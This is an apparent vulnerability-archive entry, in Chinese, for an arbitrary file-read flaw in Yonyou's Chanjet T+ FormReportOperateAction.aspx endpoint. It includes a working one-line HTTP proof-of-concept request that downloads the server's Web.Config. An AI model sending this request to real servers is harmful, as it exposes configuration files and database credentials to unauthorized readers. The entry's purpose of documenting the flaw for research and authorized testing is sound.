---
title: 畅捷通T+ /tplus/FormReport/FormReportOperateAction.aspx 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 用友
product: 畅捷通T+
published: '2026-02-28'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/x2GlMTn_ZKrCcBErvhgU8VOG9cPHarXG8ImnHfjksvbDH7wm0wmMxK0DS2JOg2raw8hlsy4Y3tbey9uutiSMyJ_mKhpaQzfr9IncccAILSD3NSnbgqacUaFhYzpV1w
references:
- https://www.gm7.org/archives/55482
- https://cn-sec.com/archives/2578791.html
- https://cn-sec.com/archives/tag/formreportoperateaction
- https://www.gm7.org/archives/77851
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://cn-sec.com/archives/5105811.html
---

# 畅捷通T+ /tplus/FormReport/FormReportOperateAction.aspx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x2GlMTn_ZKrCcBErvhgU8VOG9cPHarXG8ImnHfjksvbDH7wm0wmMxK0DS2JOg2raw8hlsy4Y3tbey9uutiSMyJ_mKhpaQzfr9IncccAILSD3NSnbgqacUaFhYzpV1w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：畅捷通T+
- **收录日期**：2026-02-28
- **PoC 状态**：Public

## 描述

畅捷通T+是用友畅捷通公司推出的一款面向中小企业的企业管理软件。其/tplus/FormReport/FormReportOperateAction.aspx接口存在文件读取漏洞。攻击者可通过preload、__Action、filepath参数读取服务器上的任意文件，包括配置文件、源代码等敏感信息，可能导致数据库凭证泄露、服务器权限被完全控制。

## PoC

```http
GET /tplus/FormReport/FormReportOperateAction.aspx?preload=1&__Action=DownLoadFile&filepath=/Web.Config HTTP/1.1
```

独立文件：[`pocs/2026/2026_畅捷通t-tplus-formreport-formreportoperateaction-aspx-文件读取漏洞.http`](../../pocs/2026/2026_畅捷通t-tplus-formreport-formreportoperateaction-aspx-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.gm7.org/archives/55482
- https://cn-sec.com/archives/2578791.html
- https://cn-sec.com/archives/tag/formreportoperateaction
- https://www.gm7.org/archives/77851
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://cn-sec.com/archives/5105811.html
